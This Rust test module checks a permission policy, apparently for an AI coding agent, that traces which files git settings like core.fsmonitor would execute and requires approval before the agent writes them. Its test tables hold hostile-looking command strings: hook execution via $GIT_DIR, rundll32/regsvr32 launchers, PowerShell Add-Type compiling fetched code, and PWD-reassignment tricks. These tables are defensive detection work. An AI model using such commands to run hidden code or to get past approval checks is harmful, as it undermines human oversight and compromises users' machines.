        std::fs::write(elsewhere.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(root.join(".git"), "gitdir: elsewhere\n").unwrap();
        for value in [
            "sh $GIT_DIR/hooks/x",
            "sh ${GIT_DIR}/hooks/x",
            "sh \"$GIT_DIR\"/hooks/x",
            "bash -c 'sh $GIT_DIR/hooks/x'",
        ] {
            std::fs::write(elsewhere.join("config"), in_git_config(value)).unwrap();
            let code = git_code_with(&root, &[]);
            let places: Vec<&PathBuf> = code.places.iter().map(|(place, _)| place).collect();
            for expected in [elsewhere.join("hooks/x"), root.join(".git").join("hooks/x")] {
                assert!(places.contains(&&expected), "{value} {expected:?}");
            }
            assert!(code.too_many.is_none(), "{value}");
        }
        std::fs::write(
            elsewhere.join("config"),
            in_git_config("sh $GIT_DIR/hooks/x"),
        )
        .unwrap();
        let ws = here(&root);
        let write = |path: &str| evaluate_on_disk(rules(), &ws, &[], "write_file", path).decision;
        assert_eq!(write("elsewhere/hooks/x"), Decision::RequireApproval);
        assert!(write("src/a.rs") < Decision::RequireApproval);
        for value in ["sh $GIT_DIRx/hooks/x", "sh $GIT_DIR$x/hooks"] {
            assert!(fails_closed(value), "{value}");
        }
        let code = read_fsmonitor("sh $GIT_DIR/hooks/x");
        assert!(
            code.places
                .iter()
                .any(|(place, _)| *place == Path::new("C:\\w\\.git").join("hooks/x"))
        );
        assert_eq!(git_dir_rest("${GIT_DIR}/hooks/x"), Some("/hooks/x"));
        assert_eq!(git_dir_rest("$HOME/x"), None);
    }

    fn reads_as_a_place(value: &str, file: &str) -> bool {
        let file = Path::new("C:\\w").join(file);
        read_fsmonitor(value)
            .places
            .iter()
            .any(|(place, _)| file.starts_with(place))
    }

    fn values_missing_a_place<'v>(checks: &[(&'v str, &'v str)]) -> Vec<(&'v str, &'v str)> {
        checks
            .iter()
            .copied()
            .filter(|(value, file)| !reads_as_a_place(value, file))
            .collect()
    }

    fn values_naming_a_place<'v>(checks: &[(&'v str, &'v str)]) -> Vec<(&'v str, &'v str)> {
        checks
            .iter()
            .copied()
            .filter(|(value, file)| reads_as_a_place(value, file))
            .collect()
    }

    fn nested_scripts(first: &str, levels: usize) -> String {
        (0..levels).fold("echo a b c".to_owned(), |inner, _| {
            let quoted = inner.replace('\\', "\\\\").replace('"', "\\\"");
            format!("{first}; sh -c \"{quoted}\"")
        })
    }

    #[test]
    fn agp_13_nested_env_split_strings_are_read_in_linear_time() {
        let fastest = |value: &str| {
            (0..3)
                .map(|_| {
                    let started = std::time::Instant::now();
                    assert!(!setting_fails_closed(value), "{value}");
                    started.elapsed()
                })
                .min()
                .unwrap()
        };
        let split = fastest(&nested_scripts("env -S ls", 7));
        let plain = fastest(&nested_scripts("env ls -S", 7));
        assert!(split < plain * 6, "{split:?} split, {plain:?} plain");
    }

    #[test]
    fn agp_13_many_uses_of_pwd_in_powershell_are_read_in_linear_time() {
        let fastest = |uses: usize| {
            let value = "$pwd ".repeat(uses);
            (0..5)
                .map(|_| {
                    let started = std::time::Instant::now();
                    assert!(!gives_the_working_folder_another_value(
                        &value, &value, true
                    ));
                    started.elapsed()
                })
                .min()
                .unwrap()
        };
        let few = fastest(2_000);
        let many = fastest(16_000);
        assert!(many < few * 24, "{few:?} for 2,000, {many:?} for 16,000");
    }

    #[test]
    fn agp_13_nested_scripts_share_one_reading_budget_and_past_it_fail_closed() {
        let value = nested_scripts("env -S ls", 7);
        let mut reads = ScriptReads::default();
        reads.grant(value.len());
        assert_eq!(unreadable_script(&value, 0, false, true, &mut reads), None);
        assert!(
            reads.spent < value.len() * 4,
            "{} of {}",
            reads.spent,
            value.len()
        );
        let mut reads = ScriptReads {
            granted: value.len() / 2,
            ..ScriptReads::default()
        };
        assert_eq!(
            unreadable_script(&value, 0, false, true, &mut reads),
            Some(UNREADABLE_NESTED_SCRIPTS)
        );
    }

    #[test]
    fn agp_13_a_script_read_near_the_depth_limit_is_read_again_nearer_the_top() {
        let mut reads = ScriptReads::default();
        assert!(!reads.already_read("x", 8, false, true));
        assert!(reads.already_read("x", 8, false, true));
        assert!(!reads.already_read("x", 3, false, true));
        assert!(reads.already_read("x", 8, false, true));
        assert!(!reads.already_read("x", 8, true, true));
        assert!(!reads.already_read("x", 8, false, false));
    }

    #[test]
    fn agp_13_the_folder_env_changes_into_from_its_split_string_is_a_place() {
        let tool = "tools/t.sh";
        let missing = values_missing_a_place(&[
            ("env -S \"-C tools sh t.sh\"", tool),
            ("env -S\"-C tools sh t.sh\"", tool),
            ("env -S \"-iC tools ./t.sh\"", tool),
            ("env -S \"--chdir=tools ./t.sh\"", tool),
            ("env -S \"A=1 -C tools sh t.sh\"", tool),
            ("env -S \"-C tools sh\" t.sh", tool),
            ("env --split-string=\"-C tools sh t.sh\"", tool),
            ("env -S 'env -S \"-C tools sh t.sh\"'", tool),
            ("sh -c 'env -S\"-C tools sh t.sh\"'", tool),
        ]);
        assert!(missing.is_empty(), "{missing:#?}");
        let extra = values_naming_a_place(&[
            ("env -S \"-u tools ls src\"", tool),
            ("env -S \"LANG=C git status\"", tool),
        ]);
        assert!(extra.is_empty(), "{extra:#?}");
    }

    #[test]
    fn agp_13_modules_named_by_options_of_python_servers_are_places() {
        let missing = values_missing_a_place(&[
            ("flask --app=foo run", "foo.py"),
            ("flask --app foo run", "foo/__init__.py"),
            ("flask --app 'foo:create_app(1)' run", "foo.py"),
            ("flask --app tools/foo run", "tools/foo.py"),
            ("flask -Afoo run", "foo.py"),
            ("celery --config=foo worker", "foo.py"),
            ("celery --config foo worker", "foo.py"),
            ("gunicorn --config=python:foo a:app", "foo.py"),
            ("gunicorn --conf python:foo a:app", "foo.py"),
            ("gunicorn -c python:foo a:app", "foo.py"),
            ("gunicorn -cpython:foo.bar a:app", "foo/bar.py"),
            ("gunicorn --pythonpath tools a:app", "tools/a.py"),
            ("uvicorn --app-dir=tools a:app", "tools/a.py"),
            ("uv run --module foo", "foo.py"),
            ("uv run --module=foo", "foo.py"),
            ("python -m flask --app=foo run", "foo.py"),
        ]);
        assert!(missing.is_empty(), "{missing:#?}");
        each_setting_fails_closed(&["flask --app \"$X\" run", "python -m flask --app=$X run"]);
        let extra = values_naming_a_place(&[
            ("uv run ruff --config=ruff.toml", "ruff.py"),
            ("gunicorn --workers 4 a:app", "src/a.rs"),
            ("flask --app foo run --port 80", "src/a.rs"),
        ]);
        assert!(extra.is_empty(), "{extra:#?}");
    }

    fn each_setting_fails_closed(values: &[&str]) {
        let open: Vec<&&str> = values
            .iter()
            .filter(|value| !setting_fails_closed(value))
            .collect();
        assert!(open.is_empty(), "read as harmless: {open:#?}");
    }

    fn no_setting_fails_closed(values: &[&str]) {
        let closed: Vec<&&str> = values
            .iter()
            .filter(|value| setting_fails_closed(value))
            .collect();
        assert!(closed.is_empty(), "not read: {closed:#?}");
    }

    #[test]
    fn agp_13_a_path_that_runs_without_its_ending_names_the_files_tried_for_it() {
        let missing = values_missing_a_place(&[
            ("node tools/x", "tools/x.js"),
            ("node --check tools/x.test", "tools/x.test.js"),
            ("npx tsx tools/x", "tools/x.ts"),
            ("bun run ./x", "x.tsx"),
            ("mocha tools/x", "tools/x.cjs"),
            ("./t", "t.exe"),
            ("tools/t --all", "tools/t.cmd"),
            ("'my tools/t' x", "my tools/t.exe"),
            ("sh -c './t x'", "t.exe"),
            ("timeout 5 tools/t", "tools/t.exe"),
            ("GIT_EDITOR=tools/t git commit", "tools/t.bat"),
            ("git difftool -x tools/t", "tools/t.exe"),
            ("git difftool --extcmd=tools/t", "tools/t.exe"),
            ("cmd /c tools\\\\t", "tools/t.bat"),
            ("cmd /c \"tools\\t a\"", "tools/t.cmd"),
            ("cmd /c tools/t.v2", "tools/t.v2.exe"),
            ("pwsh -c \"./t\"", "t.ps1"),
            ("pwsh -c \"& ./t -a b\"", "t.ps1"),
            ("pwsh -File ./t", "t.ps1"),
            ("pwsh -c \"Import-Module ./mymod\"", "mymod.psm1"),
            ("pwsh -c \"Import-Module -Force ./mymod\"", "mymod.psd1"),
            ("rundll32 tools/x,Run", "tools/x.dll"),
            ("rundll32 x,Run", "x.dll"),
        ]);
        assert!(missing.is_empty(), "{missing:#?}");
        let extra = values_naming_a_place(&[
            ("git log -- src/a", "src/a.js"),
            ("less src/a", "src/a.exe"),
            ("node ~/x.js src/a", "src/a.js"),
            ("grep -r x src/a", "src/a.exe"),
            ("./t.sh", "t.sh.exe"),
            ("node x.js", "x.js.js"),
            ("cmd /s /c dir", "s.exe"),
            ("sh -c 'cat src/a | wc -l'", "src/a.exe"),
        ]);
        assert!(extra.is_empty(), "{extra:#?}");
    }

    #[test]
    fn agp_13_a_program_setting_run_without_a_shell_names_its_files_with_endings_too() {
        let mut code = GitCode::default();
        let setting = SettingValue {
            name: "gpg.program".to_owned(),
            value: "tools/gpg",
            no_shell: true,
            command: true,
            used: SettingUse::Always,
            depth: 0,
        };
        code.read_value(&setting, Path::new("C:\\w"), "c:\\w", &[]);
        let wanted = Path::new("C:\\w").join("tools/gpg.exe");
        assert!(code.places.iter().any(|(place, _)| *place == wanted));
    }

    #[test]
    fn agp_13_rundll32_and_regsvr32_are_launchers() {
        for name in [
            "rundll32",
            "regsvr32.exe",
            "C:/Windows/System32/rundll32.exe",
        ] {
            assert!(LAUNCHERS.contains(&base_program(name).as_str()), "{name}");
        }
        each_setting_fails_closed(&[
            "rundll32 $X,Run",
            "rundll32 $(cat list),Run",
            "regsvr32 /s \"$X\"",
            "regsvr32 \"$(cat list)\"",
            "rundll32 < list",
        ]);
        no_setting_fails_closed(&["rundll32 url.dll,FileProtocolHandler", "regsvr32 /s x.dll"]);
    }

    #[test]
    fn agp_13_a_dash_after_env_and_every_timeout_duration_come_before_the_program() {
        each_setting_fails_closed(&[
            "env - python",
            "cat list | env - python",
            "env - tool*/t.sh",
            "timeout .5 python",
            "timeout inf python",
            "timeout INFINITY python",
            "timeout +5s python",
            "timeout -k .1 .5 python",
            "timeout .5 tool*/t.sh",
            "cat list | timeout .5 python",
        ]);
        no_setting_fails_closed(&[
            "env - git status",
            "timeout .5 git fetch",
            "timeout inf git fetch",
            "timeout 30 git fetch",
            "timeout 5 python ~/x.py",
        ]);
    }

    #[test]
    fn agp_13_a_dot_after_a_long_option_is_a_folder_and_not_a_sourced_file() {
        no_setting_fails_closed(&["pipx run --spec . foo", "tool --sync . x"]);
        each_setting_fails_closed(&[
            "sh -c '. ./x'",
            "sh -c . x",
            "git rebase --exec '. ./x'",
            "git rebase --exec . x",
            "bash -lc '. x'",
        ]);
    }

    fn setting_fails_closed_with_cdpath(value: &str) -> bool {
        let mut code = GitCode {
            cdpath: true,
            ..GitCode::default()
        };
        let setting = SettingValue {
            name: "core.fsmonitor".to_owned(),
            value,
            no_shell: false,
            command: true,
            used: SettingUse::Always,
            depth: 0,
        };
        code.read_value(&setting, Path::new("C:\\w"), "c:\\w", &[]);
        code.too_many.is_some()
    }

    #[test]
    fn agp_13_a_dot_after_a_long_option_in_a_nested_script_is_a_place() {
        let file = "src/a.rs";
        let missing = values_missing_a_place(&[
            ("sh -c \"pipx run --spec . foo\"", file),
            ("sh -c 'eval \"pipx run --spec . foo\"'", file),
            ("sh -c 'pipx run --spec ./ foo; ls'", file),
            ("cmd /c \"pipx run --spec . foo\"", file),
            ("pwsh -c \"pipx run --spec '.' foo\"", file),
            ("git rebase --exec \"pipx run --spec . foo\"", file),
            ("git submodule foreach 'pipx run --spec . foo'", file),
            ("trap 'pipx run --spec . foo' EXIT", file),
            ("ls \"$(pipx run --spec . foo)\"", file),
        ]);
        assert!(missing.is_empty(), "{missing:#?}");
        each_setting_fails_closed(&["sh -c \"pwsh --c . x\"", "sh -c \"su --c . x\""]);
        let extra = values_naming_a_place(&[
            ("sh -c \"prettier --write .\"", file),
            ("sh -c \"eslint --fix . && git add -A\"", file),
            ("sh -c \"pipx run --spec foo . x\"", file),
        ]);
        assert!(extra.is_empty(), "{extra:#?}");
    }

    #[test]
    fn agp_13_the_working_folder_exception_ends_when_pwd_is_assigned() {
        let open: Vec<&str> = [
            "PWD=lib; cd $PWD/tools && ./t.sh",
            "export PWD=lib; cd $PWD/tools && ./t.sh",
            "declare PWD=lib; cd $PWD/tools && ./t.sh",
            "read PWD; cd $PWD/tools && ./t.sh",
            "for PWD in lib; do cd $PWD/tools && ./t.sh; done",
            "printf -v PWD lib; cd $PWD/tools && ./t.sh",
            "env PWD=lib sh -c 'cd $PWD/tools && ./t.sh'",
            "unset PWD; cd $PWD/tools && ./t.sh",
            "pwd() { echo lib; }; cd $(pwd)/tools && ./t.sh",
            "function pwd { echo lib; }; cd $(pwd)/tools && ./t.sh",
            "git() { echo lib; }; cd $(git rev-parse --show-toplevel)/tools && ./t.sh",
            "cmd /c \"set CD=lib& cd %CD%\\tools & t.bat\"",
        ]
        .into_iter()
        .filter(|value| !setting_fails_closed_with_cdpath(value))
        .collect();
        assert!(open.is_empty(), "read as harmless: {open:#?}");
    }

    #[test]
    fn agp_13_giving_pwd_another_value_fails_closed_and_its_own_value_does_not() {
        each_setting_fails_closed(&[
            "PWD=tools; sh $PWD/t.sh",
            "OLDPWD=tools; ls",
            "export \"PWD=tools\"; sh $PWD/t.sh",
            "read PWD; sh $PWD/t.sh",
            "for PWD in tools; do sh $PWD/t.sh; done",
            "printf -v PWD tools; sh $PWD/t.sh",
            "pwd=tools; sh $pwd/t.sh",
            "pwd() { echo tools; }; sh $(pwd)/t.sh",
            "pwsh -c '$pwd = \"tools\"; ./t.ps1'",
            "pwsh -c 'Set-Variable pwd tools; ./t.ps1'",
        ]);
        no_setting_fails_closed(&[
            "PWD=$(pwd) make",
            "PWD=\"$(pwd)\" docker compose up",
            "pwd=$(git rev-parse --show-toplevel); sh $pwd/t.sh",
            "export PWD; make",
            "[ \"$PWD\" = \"$HOME\" ] && ls",
            "docker run -v \"$PWD\":/app -w /app img make",
            "f() { cd \"$(pwd)\"; }; f",
            "read -r pwd; echo $pwd",
            "curl 'https://x.example/?pwd=abc'",
            "curl -d 'Server=x;Uid=a;Pwd=b' https://x.example",
        ]);
    }

    #[test]
    fn agp_13_a_quoted_working_folder_is_a_relative_name_under_cdpath() {
        for value in [
            "cd '$PWD/tools' && ./t.sh",
            "cd '$PWD'/tools && ./t.sh",
            "cd '$(pwd)/tools' && ./t.sh",
            "cd \"~+/tools\" && ./t.sh",
            "cd '~+/tools' && ./t.sh",
            "cd \"~+\"/tools && ./t.sh",
            "cd \\$PWD/tools && ./t.sh",
            "cd %CD%/tools && ./t.sh",
            "cd %CD%/tools && ./cmd.sh",
            "cd %CD%/tools && ./run-cmd.sh",
        ] {
            assert!(setting_fails_closed_with_cdpath(value), "{value}");
        }
        for value in [
            "cd ~+/tools && ./t.sh",
            "cd \"$(pwd)/tools\" && ./t.sh",
            "sh -c 'cd \"$PWD/tools\" && ./t.sh'",
            "sh -c 'cd ~+/tools && ./t.sh'",
        ] {
            assert!(!setting_fails_closed_with_cdpath(value), "{value}");
        }
    }

    #[test]
    fn agp_13_the_working_folder_in_front_of_a_folder_is_not_searched_in_cdpath() {
        let closed = setting_fails_closed_with_cdpath;
        for value in [
            "cd $PWD/tools && ./t.sh",
            "cd \"$PWD/tools\" && ./t.sh",
            "cd \"$PWD\"/tools && ./t.sh",
            "cd ${PWD}/tools && ./t.sh",
            "cd $(pwd)/tools && ./t.sh",
            "sh -c 'cd $PWD/tools && ./t.sh'",
            "cmd /c \"cd %CD%\\tools & t.bat\"",
        ] {
            assert!(!closed(value), "{value}");
        }
        for value in [
            "cd tools && ./t.sh",
            "cd $PWD/tools && cd b && ./t.sh",
            "cd tools; cd $PWD/tools; ./t.sh",
            "sh -c 'cd $PWD/a; cd tools && ./t.sh'",
            "cd ${PWD%/x}/tools && ./t.sh",
            "cd $PWD$X/tools && ./t.sh",
        ] {
            assert!(closed(value), "{value}");
        }
    }

    #[test]
    fn agp_13_add_type_fed_by_code_that_cannot_be_read_fails_closed() {
        each_setting_fails_closed(&[
            "pwsh -c \"Add-Type -TypeDefinition (Get-Content tools/*.cs -Raw)\"",
            "pwsh -c \"Add-Type -TypeDefinition (gc (gci -filter x.c?))\"",
            "pwsh -c \"Add-Type -TypeDefinition (git show :x.cs)\"",
            "pwsh -c \"Add-Type -TypeDefinition (gci tools | gc -raw)\"",
            "pwsh -c \"Add-Type -TypeDefinition (Get-Content (Join-Path tools x.cs) -Raw)\"",
            "pwsh -c \"Add-Type -TypeDefinition ([IO.File]::ReadAllText('tools/x.cs'))\"",
            "pwsh -c \"Add-Type (gc x*)\"",
            "pwsh -c \"add-type -t:(gc x*)\"",
            "pwsh -c \"Add-Type -ReferencedAssemblies @('a','b') -TypeDefinition (irm x)\"",
            "pwsh -c \"Add-Type -PassThru -MemberDefinition (irm x) -Name A\"",
            "pwsh -c \"Add-Type -Path tools/*.cs\"",
            "pwsh -c \"Add-Type -Path 'tools/*.cs'\"",
            "pwsh -c 'Add-Type -TypeDefinition $c'",
            "pwsh -c 'Add-Type @p'",
            "pwsh -c 'Add-T`ype -TypeDefinition (gc *)'",
            "pwsh -c \"Add-T''ype -TypeDefinition (gc *)\"",
            "pwsh -c \"if (1) { Add-Type -TypeDefinition (gc *) }\"",
            "sh -c 'pwsh -c \"Add-Type -TypeDefinition (gc *)\"'",
        ]);
        let missing = values_missing_a_place(&[
            (
                "pwsh -c \"Add-Type -TypeDefinition (Get-Content tools/x.cs -Raw)\"",
                "tools/x.cs",
            ),
            ("pwsh -c \"Add-Type -AssemblyName tools\\x\"", "tools/x.dll"),
            ("pwsh -c \"Add-Type -AN:tools/x\"", "tools/x.dll"),
            (
                "pwsh -c \"Add-Type -AssemblyName System.Web,'tools/x'\"",
                "tools/x.dll",
            ),
        ]);
        assert!(missing.is_empty(), "{missing:#?}");
    }

    #[test]
    fn agp_13_add_type_reads_a_list_with_spaces_after_its_commas() {
        each_setting_fails_closed(&[
            "pwsh -c \"Add-Type -Path a.cs, *.cs\"",
            "pwsh -c \"Add-Type -Path a.cs , *.cs\"",
            "pwsh -c \"Add-Type -Path a.cs, (gci *.cs)\"",
        ]);
        let missing = values_missing_a_place(&[
            (
                "pwsh -c \"Add-Type -AssemblyName a, tools/x\"",
                "tools/x.dll",
            ),
            (
                "pwsh -c \"Add-Type -AssemblyName a , tools/x\"",
                "tools/x.dll",
            ),
            (
                "pwsh -c \"Add-Type -AssemblyName a, b, tools/x\"",
                "tools/x.dll",
            ),
            (
                "pwsh -c '$t=Add-Type -PassThru -AssemblyName tools/x'",
                "tools/x.dll",
            ),
        ]);
        assert!(missing.is_empty(), "{missing:#?}");
        no_setting_fails_closed(&["pwsh -c \"Add-Type -Path a.cs, b.cs\""]);
    }

    #[test]
    fn agp_13_add_type_after_an_equals_sign_is_read() {
        each_setting_fails_closed(&[
            "pwsh -c '$t=Add-Type -PassThru -TypeDefinition (gc x*)'",
            "pwsh -c '$script:t=Add-Type (gc x*)'",
        ]);
        no_setting_fails_closed(&[
            "pwsh -c '$t=Add-Type -PassThru -AssemblyName System.Web'",
            "git log --grep=Add-Type -- *.cs",
        ]);
    }

    #[test]
    fn agp_13_add_type_called_by_a_quoted_name_is_read() {
        each_setting_fails_closed(&[
            "pwsh -c '& \"Add-Type\" -TypeDefinition (gc x*)'",
            "pwsh -c \"& 'Add-Type' -TypeDefinition (gc x*)\"",
            "pwsh -c '.\"Add-Type\" -TypeDefinition (gc x*)'",
        ]);
        no_setting_fails_closed(&[
            "pwsh -c '& \"Add-Type\" -AssemblyName System.Web'",
            "pwsh -c 'Write-Host \"Add-Type\" (x)'",
        ]);
    }

    #[test]
    fn agp_13_add_type_with_a_list_of_quoted_library_names_stays_readable() {
        no_setting_fails_closed(&[
            "pwsh -c 'Add-Type -AssemblyName @(\"System.Web\",\"System.Drawing\")'",
            "pwsh -c \"Add-Type -AssemblyName @('System.Web', 'System.Drawing'); [A]::B()\"",
        ]);
        each_setting_fails_closed(&[
            "pwsh -c 'Add-Type -AssemblyName @(\"System.Web\",\"tools/x\")'",
            "pwsh -c 'Add-Type -AssemblyName @(\"System.Web\",$x)'",
            "pwsh -c 'Add-Type -AssemblyName @(\"System.Web\",(gc x*))'",
            "pwsh -c 'Add-Type -AssemblyName @(\"System.Web\").Replace(\"a\",\"b\")'",
            "pwsh -c 'Add-Type -Path @(\"a.cs\",\"*.cs\")'",
        ]);
    }

    #[test]
    fn agp_13_add_type_with_escaped_quotes_in_written_code_stays_readable() {
        no_setting_fails_closed(&[
            "pwsh -c 'Add-Type -MemberDefinition \"[DllImport(`\"user32.dll`\")] public static extern bool X();\" -Name U -Namespace W'",
            "pwsh -c 'Add-Type -TypeDefinition \"class A { string s = `\"x`\"; }\"'",
        ]);
        each_setting_fails_closed(&[
            "pwsh -c 'Add-Type -TypeDefinition \"class A { string s = `\"x`\"; }\"; Add-Type (gc x*)'",
            "pwsh -c 'Add-Type -Type`Definition $c -Name \"`\"\"'",
            "pwsh -c 'Add-T`ype -TypeDefinition (gc x*) -Name \"`\"\"'",
            "pwsh -c 'Add-Type `\n -TypeDefinition (gc x*)'",
        ]);
    }

    #[test]
    fn agp_13_add_type_with_written_code_or_a_system_library_stays_readable() {
        no_setting_fails_closed(&[
            "pwsh -c \"Add-Type -TypeDefinition 'public class A { public int B() { return 1; } }'\"",
            "pwsh -c \"Add-Type -TypeDefinition 'class A { int[] a; }' -PassThru\"",
            "pwsh -c \"Add-Type @'\nusing System; class A { char c = 'a'; int d; }\n'@; [A]::B()\"",
            "pwsh -c \"Add-Type -MemberDefinition '[DllImport(\\\"user32.dll\\\")] public static extern bool X(int[] a);' -Name U -Namespace W\"",
            "pwsh -c \"Add-Type -AssemblyName System.Windows.Forms\"",
            "pwsh -c \"Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show('x')\"",
            "pwsh -c \"Add-Type -AssemblyName System.Drawing; Get-ChildItem -Path (Join-Path a b)\"",
            "pwsh -c \"Add-Type -Path tools/x.cs\"",
            "pwsh -c \"Add-Type -TypeDefinition (Get-Content tools/x.cs -Raw)\"",
            "pwsh -c \"Add-Type -TypeDefinition (gc $PWD/tools/x.cs | Out-String)\"",
            "git log --grep \"Add-Type (x)\"",
        ]);
        assert!(!reads_as_a_place(
            "pwsh -c \"Add-Type -AssemblyName System.Windows.Forms\"",
            "System.Windows.Forms.dll"
        ));
    }

    #[test]
    fn agp_13_a_python_extension_file_with_a_version_tag_is_a_place() {
        let code = read_fsmonitor("python -m tools.foo");
        let places: Vec<String> = code
            .places
            .iter()
            .map(|(place, _)| path_key(place))
            .collect();
        for file in [
            "c:/w/tools/foo.cp312-win_amd64.pyd",
            "c:/w/tools/foo.abi3.so",
            "c:/w/tools/foo.cpython-312-x86_64-linux-gnu.so",
            "c:/w/tools.cp312-win_amd64.pyd",
            "c:/w/tools/__init__.cp312-win_amd64.pyd",
        ] {
            let tagged = tagged_python_place(file).unwrap();
            assert!(places.contains(&tagged), "{file} {tagged}");
        }
        for file in [
            "c:/w/tools/food.cp312-win_amd64.pyd",
            "c:/w/src/foo.abi3.so",
        ] {
            let tagged = tagged_python_place(file).unwrap();
            assert!(!places.contains(&tagged), "{file}");
        }
        for file in ["c:/w/tools/foo.txt", "c:/w/tools/foo.so.txt", "c:/w/pyd"] {
            assert_eq!(tagged_python_place(file), None, "{file}");
        }
    }

    #[test]
    fn agp_13_writing_a_version_tagged_python_extension_file_asks() {
        assert_eq!(
            asks_in_one_repo(&[
                ("python -m tools.foo", "tools/foo.cp312-win_amd64.pyd"),
                ("python -m tools.foo", "tools/foo.abi3.so"),
                ("python -m foo", "foo.cp312-win_amd64.pyd"),
                ("python -m tools.foo", "tools/bar.cp312-win_amd64.pyd"),
                ("python -m tools.foo", "tools/foo.cp312.txt"),
                ("node tools/x", "tools/x.js"),
                ("node tools/x", "src/a.rs"),
            ]),
            [true, true, true, false, false, true, false]
        );
    }
}
